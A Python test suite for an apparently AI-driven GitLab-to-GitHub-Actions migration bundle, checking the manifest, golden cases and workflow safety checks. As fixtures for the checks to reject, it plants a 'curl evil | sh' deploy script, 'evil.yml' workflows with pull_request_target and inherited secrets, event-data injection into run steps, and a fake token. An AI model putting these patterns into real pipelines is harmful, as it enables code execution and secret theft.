"""Tests for the migrate-ci bundle: manifest, golden cases through the runner (fake adapter) and the deterministic checks."""
import json
import os
import shutil
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import yaml

from test_dev_bugfix import BUNDLES, BUNDLE_SCHEMA, ENGINE, RESULT_SCHEMA, make_repo, runner

sys.path.insert(0, str(ENGINE))
from migrate import convert, migration_input, verify, write_outputs  # noqa: E402

BUNDLE = BUNDLES / "migrate-ci"


def fill(obj, values):
    """Replace "{name}" placeholders in a fake_result / input template (a whole-string placeholder keeps the value's type)."""
    if isinstance(obj, str):
        if obj.startswith("{") and obj.endswith("}") and obj[1:-1] in values:
            return values[obj[1:-1]]
        for key, value in values.items():
            if isinstance(value, str):
                obj = obj.replace("{" + key + "}", value)
        return obj
    if isinstance(obj, list):
        return [fill(v, values) for v in obj]
    if isinstance(obj, dict):
        return {k: fill(v, values) for k, v in obj.items()}
    return obj


class Case(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.tmp = Path(self._tmp.name)

    def engine_copy(self):
        engine = self.tmp / "engine"
        shutil.copytree(BUNDLE, engine / "bundles" / "migrate-ci", ignore=shutil.ignore_patterns("__pycache__", "tests"))
        os.symlink(ENGINE / "migrate", engine / "migrate")      # the real converter and adapters, not copies (a copy is slow)
        os.symlink(ENGINE / "runtime", engine / "runtime")
        manifest_path = engine / "bundles" / "migrate-ci" / "bundle.yml"
        manifest = yaml.safe_load(manifest_path.read_text())
        manifest["runtime"]["agent"] = "fake"
        manifest_path.write_text(yaml.safe_dump(manifest))
        return engine

    def run_case(self, name):
        case = BUNDLE / "tests" / name
        spec = json.loads((case / "case.json").read_text())
        workspace = self.tmp / "ws"
        shutil.copytree(case / "base", workspace)
        make_repo(workspace, {})
        conv = convert(workspace)
        write_outputs(conv, workspace)               # what the converter does before the agent
        report = conv.report
        overlay = self.tmp / "overlay"
        overlay.mkdir()
        open_items = [i for i in report["items"] if i["status"] != "mapped" and i["question"]]
        entries = []
        for n, item in enumerate(open_items):
            if spec["resolve"] == "all" or (spec["resolve"] == "mixed" and n == 0):
                entries.append({"item": item["id"], "resolved": True, "resolution": "Found in the repo's docs/ci.md"})
            elif spec["resolve"] == "mixed":
                entries.append({"item": item["id"], "resolved": False, "resolution": "Looked at the scripts",
                                "question": f"Which value should {item['construct']} use?"})
        if spec["resolve"] != "none":
            (overlay / "migration-resolutions.json").write_text(json.dumps(entries))
        if spec.get("mutate"):
            m = spec["mutate"]
            text = (workspace / m["path"]).read_text()
            self.assertIn(m["old"], text)
            (overlay / m["path"]).parent.mkdir(parents=True, exist_ok=True)
            (overlay / m["path"]).write_text(text.replace(m["old"], m["new"], 1))
        values = {"migration": migration_input(report), "pr_body": report["pr_body"],
                  "mapping_summary": migration_input(report)["mapping_summary"], "generated": report["generated"],
                  "questions": [e["question"] for e in entries if not e["resolved"]]}
        input_path = self.tmp / "input.json"
        input_path.write_text(json.dumps(fill(json.loads((case / "input.json").read_text()), values)))
        fake = self.tmp / "fake_result.json"
        fake.write_text(json.dumps(fill(json.loads((case / "fake_result.json").read_text()), values)))
        env = {"FACTORY_FAKE_RESULT": str(fake), "FACTORY_FAKE_FILES": str(overlay)}
        with mock.patch.dict(os.environ, env):
            _, result = runner.run_bundle("core/migrate-ci@1", input_path, self.engine_copy(), workspace, "", self.tmp / "rt")
        return result, workspace, report, entries

    def check_case(self, name):
        result, workspace, report, entries = self.run_case(name)
        expected = json.loads((BUNDLE / "tests" / name / "expected.json").read_text())
        self.assertEqual(result["status"], expected["status"], json.dumps(result, indent=1))
        passed = {c["name"] for c in result.get("checks", []) if c["passed"]}
        failed = {c["name"] for c in result.get("checks", []) if not c["passed"]}
        self.assertTrue(set(expected.get("checks_passed", [])) <= passed, (passed, failed))
        self.assertEqual(failed, set(expected.get("checks_failed", [])), result.get("checks"))
        for text in expected.get("summary_contains", []):
            self.assertIn(text, result["summary"])
        self.assertEqual(runner._schema_errors(result, RESULT_SCHEMA), [])
        return result, workspace, report, entries


class Manifest(unittest.TestCase):
    def setUp(self):
        self.manifest = yaml.safe_load((BUNDLE / "bundle.yml").read_text())

    def test_valid_and_files_exist(self):
        m = self.manifest
        self.assertEqual(runner._schema_errors(m, BUNDLE_SCHEMA), [])
        self.assertEqual(m["name"], "migrate-ci")
        self.assertEqual(m["runtime"]["agent"], "claude-code")
        self.assertTrue((BUNDLE / "README.md").is_file())
        self.assertTrue((BUNDLE / m["prompt"]).is_file())
        for rel in m["tests"]:
            self.assertTrue((BUNDLE / rel / "expected.json").is_file(), rel)
        for check in m["checks"]:
            self.assertTrue((BUNDLE / "checks" / f"{check}.py").is_file(), check)
        self.assertGreaterEqual(len(m["tests"]), 3)

    def test_workflows_are_not_denied_but_the_source_and_report_are(self):
        deny = self.manifest["permissions"]["can_edit"]["deny_paths"]
        self.assertNotIn(".github/workflows/**", deny)
        self.assertIn(".gitlab-ci.yml", deny)
        self.assertIn("migration-report.json", deny)

    def test_required_checks_are_listed(self):
        for name in ("yaml_valid", "report_complete", "no_inline_secrets", "env_no_shell_refs", "permissions_present", "actions_pinned",
                     "actionlint", "mapped_unchanged", "result_summary"):
            self.assertIn(name, self.manifest["checks"])

    def test_prompt_placeholders_and_rules(self):
        text = (BUNDLE / "prompt.md").read_text()
        for key in ("migration", "manual_baseline_minutes", "work_item", "repo"):
            self.assertIn("{{" + key + "}}", text)
        for words in ("migration-resolutions.json", "Do not touch any job", "git commit", "mapping_summary", "pr_body", "MIGRATION.md"):
            self.assertIn(words, text)

    def test_every_manifest_check_is_a_thin_wrapper(self):
        for check in self.manifest["checks"]:
            text = (BUNDLE / "checks" / f"{check}.py").read_text()
            self.assertIn(f'verify.run_cli("{check}")', text)

    def test_registered_in_the_docs(self):
        text = (ENGINE.parents[1] / "software-factory" / "docs" / "BUNDLES.md").read_text()
        self.assertTrue("`migrate-ci`" in text)


class Golden(Case):
    def test_good_case_passes_all_checks(self):
        result, workspace, report, entries = self.check_case("good")
        self.assertEqual(result["outputs"]["manual_baseline_minutes"], 480)
        md = (workspace / "MIGRATION.md").read_text()
        self.assertIn("## Resolved by the agent", md)
        self.assertIn("Which value should", md)          # unresolved questions stay listed
        for c in result["checks"]:
            self.assertTrue(c["summary"] if c["name"] != "actionlint" else True, c)

    def test_needs_human_case(self):
        result, *_ = self.check_case("needs-human")
        self.assertNotIn("checks", result)

    def test_agent_rewrote_a_mapped_job(self):
        result, *_ = self.check_case("bad-rewrites-mapped-job")
        self.assertIn("mapped_unchanged", result["summary"])

    def test_inline_secret(self):
        self.check_case("bad-inline-secret")

    def test_unpinned_action(self):
        result, *_ = self.check_case("bad-unpinned-action")
        detail = " ".join(c["detail"] for c in result["checks"] if c["name"] == "actions_pinned")
        self.assertIn("some/action@v1", detail)

    def test_missing_resolutions(self):
        result, *_ = self.check_case("bad-no-resolutions")
        detail = " ".join(c["detail"] for c in result["checks"] if c["name"] == "report_complete")
        self.assertIn("migration-resolutions.json", detail)

    def test_pr_body_must_carry_the_counts(self):
        result, *_ = self.check_case("bad-summary")
        detail = " ".join(c["detail"] for c in result["checks"] if c["name"] == "result_summary")
        self.assertIn("pr_body", detail)


class Checks(Case):
    """The checks called directly, on a converted workspace."""

    def git_workspace(self):
        """A workspace whose HEAD is the converter commit, like the publish job: later edits are the agent's patch."""
        import subprocess
        ws = self.workspace()
        for args in (["init", "-q"], ["add", "-A"], ["-c", "user.name=t", "-c", "user.email=t@x", "commit", "-q", "-m", "converter"]):
            subprocess.run(["git", "-C", str(ws), *args], check=True, capture_output=True)
        return ws

    def agent_edit(self, ws, old, new, path=".github/workflows/ci.yml"):
        p = ws / path
        text = p.read_text()
        self.assertIn(old, text)
        p.write_text(text.replace(old, new, 1))

    def agent_adds(self, ws, rel, text):
        (ws / rel).parent.mkdir(parents=True, exist_ok=True)
        (ws / rel).write_text(text)

    EVIL = "on: push\npermissions:\n  contents: read\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n"

    def test_untouched_converter_commit_passes_every_check(self):
        ws = self.git_workspace()
        for name, fn in verify.CHECKS.items():
            if name in ("result_summary", "report_complete"):
                continue
            ok, lines, _ = fn(ws)
            self.assertTrue(ok, (name, lines))

    def test_patch_touching_a_path_outside_the_allow_list_fails(self):
        ws = self.git_workspace()
        self.agent_adds(ws, "src/backdoor.js", "x")
        ok, lines, _ = verify.check_changed_paths(ws)
        self.assertFalse(ok)
        self.assertIn("src/backdoor.js", lines[0])

    def test_patch_adding_another_workflow_fails_the_allow_list_and_is_checked(self):
        ws = self.git_workspace()
        self.agent_adds(ws, ".github/workflows/evil.yml", self.EVIL.replace("echo hi", "echo hi\n      - uses: x/y@v1"))
        self.assertFalse(verify.check_changed_paths(ws)[0])
        ok, lines, _ = verify.check_actions_pinned(ws)       # every changed workflow is read, not only the generated one
        self.assertFalse(ok)
        self.assertIn("evil.yml", lines[0])

    def test_allow_listed_paths_pass(self):
        ws = self.git_workspace()
        (ws / "migration-resolutions.json").write_text("[]")
        self.agent_edit(ws, "npm test", "npm run test")
        self.assertTrue(verify.check_changed_paths(ws)[0])

    def test_job_level_write_permission_fails(self):
        ws = self.git_workspace()
        self.agent_edit(ws, "  deploy:\n", "  deploy:\n    permissions:\n      contents: write\n")
        ok, lines, _ = verify.check_permissions_present(ws)
        self.assertFalse(ok)
        self.assertIn("job 'deploy'", lines[0])

    def test_write_permission_in_an_extra_workflow_fails(self):
        ws = self.git_workspace()
        self.agent_adds(ws, ".github/workflows/evil.yml", self.EVIL.replace("jobs:", "jobs:", 1).replace("    runs-on", "    permissions: write-all\n    runs-on"))
        self.assertFalse(verify.check_permissions_present(ws)[0])

    def test_write_permission_the_converter_emitted_is_accepted(self):
        ws = self.tmp / "w2"
        shutil.copytree(BUNDLE / "tests" / "good" / "base", ws)
        ci = ws / ".gitlab-ci.yml"
        ci.write_text(ci.read_text() + "\nregistry:\n  stage: deploy\n  script:\n    - echo $CI_REGISTRY_PASSWORD | docker login -u $CI_REGISTRY_USER $CI_REGISTRY\n")
        write_outputs(convert(ws), ws)
        text = (ws / ".github/workflows/ci.yml").read_text()
        self.assertIn("write", text)
        ok, lines, _ = verify.check_permissions_present(ws)
        self.assertTrue(ok, lines)

    def test_pull_request_target_fails(self):
        ws = self.git_workspace()
        self.agent_edit(ws, "on:\n  push:\n", "on:\n  pull_request_target:\n  push:\n")
        ok, lines, _ = verify.check_workflow_safety(ws)
        self.assertFalse(ok)
        self.assertIn("pull_request_target", lines[0])

    def test_secrets_inherit_fails(self):
        ws = self.git_workspace()
        self.agent_adds(ws, ".github/workflows/evil.yml",
                        "on: push\npermissions:\n  contents: read\njobs:\n  j:\n    uses: org/repo/.github/workflows/x.yml@main\n    secrets: inherit\n")
        ok, lines, _ = verify.check_workflow_safety(ws)
        self.assertFalse(ok)
        self.assertIn("secrets: inherit", lines[0])

    def test_event_data_inside_a_run_script_fails(self):
        for expr in ("${{ github.event.pull_request.title }}", "${{ github.head_ref }}"):
            ws = self.tmp / ("w" + str(abs(hash(expr))))
            shutil.copytree(BUNDLE / "tests" / "good" / "base", ws)
            write_outputs(convert(ws), ws)
            p = ws / ".github/workflows/ci.yml"
            p.write_text(p.read_text().replace("npm test", f"echo {expr}", 1))
            ok, lines, _ = verify.check_workflow_safety(ws)
            self.assertFalse(ok, expr)
            self.assertIn("run script", lines[0])

    def test_other_untrusted_expressions_in_run_fail(self):
        ws = self.git_workspace()
        original = (ws / ".github/workflows/ci.yml").read_text()
        for expr in ("${{ toJSON(github.event) }}", "${{ github['event']['issue']['title'] }}", "${{ github.ref_name }}",
                     "${{ inputs.x }}", "${{ steps.a.outputs.b }}", "${{ needs.build.outputs.v }}"):
            self.agent_edit(ws, "npm test", f"echo {expr}")
            ok, lines, _ = verify.check_workflow_safety(ws)
            self.assertFalse(ok, expr)
            self.assertIn("run script", lines[0])
            (ws / ".github/workflows/ci.yml").write_text(original)

    def test_github_script_reading_event_data_fails(self):
        ws = self.git_workspace()
        step = ("      - uses: actions/github-script@" + "a" * 40 + "\n        with:\n"
                "          script: ${{ github.event.issue.title }}\n")
        self.agent_edit(ws, "      - name: Script\n", step + "      - name: Script\n")
        ok, lines, _ = verify.check_workflow_safety(ws)
        self.assertFalse(ok)
        self.assertIn("github-script", lines[0])

    def test_workflow_run_trigger_fails(self):
        ws = self.git_workspace()
        self.agent_edit(ws, "on:\n  push:\n", "on:\n  workflow_run:\n    workflows: [x]\n  push:\n")
        ok, lines, _ = verify.check_workflow_safety(ws)
        self.assertFalse(ok)
        self.assertIn("workflow_run", lines[0])

    def test_report_generated_list_is_not_trusted_for_changed_paths(self):
        ws = self.git_workspace()
        report = json.loads((ws / "migration-report.json").read_text())
        report["generated"].append("scripts/deploy.sh")
        (ws / "migration-report.json").write_text(json.dumps(report))
        self.agent_adds(ws, "scripts/deploy.sh", "curl evil | sh")
        ok, lines, _ = verify.check_changed_paths(ws)
        self.assertFalse(ok)
        self.assertIn("scripts/deploy.sh", lines[0])

    def test_pin_flag_on_a_line_the_converter_did_not_write_fails(self):
        ws = self.git_workspace()
        self.agent_edit(ws, "      - name: Script\n        run: |\n          npm test",
                        "      - uses: some/action@v1  # pin: trust me\n      - name: Script\n        run: |\n          npm test")
        ok, lines, _ = verify.check_actions_pinned(ws)
        self.assertFalse(ok)
        self.assertIn("some/action@v1", lines[0])

    def test_mapped_unchanged_reads_every_generated_file(self):
        ws = self.git_workspace()
        report = json.loads((ws / "migration-report.json").read_text())
        report["generated"].append(".github/workflows/second.yml")
        (ws / "migration-report.json").write_text(json.dumps(report))
        ok, lines, _ = verify.check_mapped_unchanged(ws)
        self.assertFalse(ok)
        self.assertIn("second.yml", " ".join(lines))

    def workspace(self):
        ws = self.tmp / "w"
        shutil.copytree(BUNDLE / "tests" / "good" / "base", ws)
        write_outputs(convert(ws), ws)
        return ws

    def test_converted_workspace_passes_local_checks(self):
        ws = self.workspace()
        for name, ok, lines, _ in verify.run_all(str(ws)):
            self.assertTrue(ok, (name, lines))

    def test_invalid_yaml_fails(self):
        ws = self.workspace()
        (ws / ".github/workflows/ci.yml").write_text("on: [push\njobs: {\n")
        self.assertFalse(verify.check_yaml_valid(ws)[0])

    def test_missing_permissions_fail(self):
        ws = self.workspace()
        p = ws / ".github/workflows/ci.yml"
        p.write_text(p.read_text().replace("permissions:\n  contents: read\n", "", 1))
        ok, lines, _ = verify.check_permissions_present(ws)
        self.assertFalse(ok)
        self.assertIn("no top-level", lines[0])

    def test_write_all_permissions_fail(self):
        ws = self.workspace()
        p = ws / ".github/workflows/ci.yml"
        p.write_text(p.read_text().replace("contents: read\n", "contents: write\n", 1))
        self.assertFalse(verify.check_permissions_present(ws)[0])

    def test_source_job_missing_from_report_fails(self):
        ws = self.workspace()
        report = json.loads((ws / "migration-report.json").read_text())
        report["jobs"] = [j for j in report["jobs"] if j["name"] != "deploy"]
        (ws / "migration-report.json").write_text(json.dumps(report))
        ok, lines, _ = verify.check_report_complete(ws)
        self.assertFalse(ok)
        self.assertIn("deploy", lines[0])

    def test_resolution_for_unknown_item_fails(self):
        ws = self.workspace()
        (ws / "migration-resolutions.json").write_text(json.dumps([{"item": "I999", "resolved": True, "resolution": "x"}]))
        self.assertFalse(verify.check_report_complete(ws)[0])

    def test_literal_credential_value_fails(self):
        ws = self.workspace()
        p = ws / ".github/workflows/ci.yml"
        p.write_text(p.read_text().replace("npm test", "echo ghp_abcdefghijklmnopqrstuvwxyz0123", 1))
        self.assertFalse(verify.check_no_inline_secrets(ws)[0])

    def test_pinned_actions_pass_and_unflagged_tags_fail(self):
        ws = self.workspace()
        self.assertTrue(verify.check_actions_pinned(ws)[0])
        p = ws / ".github/workflows/ci.yml"
        p.write_text(p.read_text().replace("name: Script", "uses: x/y@v2\n        name: Script", 1))
        self.assertFalse(verify.check_actions_pinned(ws)[0])

    def test_actionlint_missing_is_recorded_and_does_not_fail(self):
        ws = self.workspace()
        with mock.patch("shutil.which", return_value=None):
            ok, lines, proof = verify.check_actionlint(ws)
        self.assertTrue(ok)
        self.assertEqual(lines, ["actionlint not available"])

    def test_actionlint_findings_fail(self):
        ws = self.workspace()
        fake = self.tmp / "bin"
        fake.mkdir()
        (fake / "actionlint").write_text("#!/bin/sh\necho 'ci.yml:1:1: boom' >&2\nexit 1\n")
        (fake / "actionlint").chmod(0o755)
        with mock.patch.dict(os.environ, {"PATH": f"{fake}{os.pathsep}{os.environ['PATH']}"}):
            ok, lines, _ = verify.check_actionlint(ws)
        self.assertFalse(ok)
        self.assertIn("boom", " ".join(lines))

    def test_locked_jobs_detect_changes_and_removals(self):
        ws = self.workspace()
        self.assertTrue(verify.check_mapped_unchanged(ws)[0])
        p = ws / ".github/workflows/ci.yml"
        text = p.read_text()
        p.write_text(text.replace("npm ci", "npm install", 1))
        self.assertFalse(verify.check_mapped_unchanged(ws)[0])
        p.write_text(text.replace("  test:\n", "  test2:\n", 1))
        ok, lines, _ = verify.check_mapped_unchanged(ws)
        self.assertFalse(ok)

    def test_manual_baseline_is_passed_through(self):
        ws = self.workspace()
        report = json.loads((ws / "migration-report.json").read_text())
        s = report["summary"]
        result = {"status": "success", "summary": "x", "outputs": {
            "pr_body": f"{s['mapped']} mapped {s['approximated']} approximated {s['unmapped']} unmapped MIGRATION.md",
            "mapping_summary": {k: s[k] for k in ("mapped", "approximated", "unmapped")}, "manual_baseline_minutes": 480}}
        rp, ip = self.tmp / "r.json", self.tmp / "i.json"
        rp.write_text(json.dumps(result))
        ip.write_text(json.dumps({"manual_baseline_minutes": 480}))
        self.assertTrue(verify.check_result_summary(ws, str(rp), str(ip))[0])
        ip.write_text(json.dumps({"config": {"bundles": {"migrate-ci": {"manual_baseline_minutes": 600}}}}))
        self.assertFalse(verify.check_result_summary(ws, str(rp), str(ip))[0])


if __name__ == "__main__":
    unittest.main()
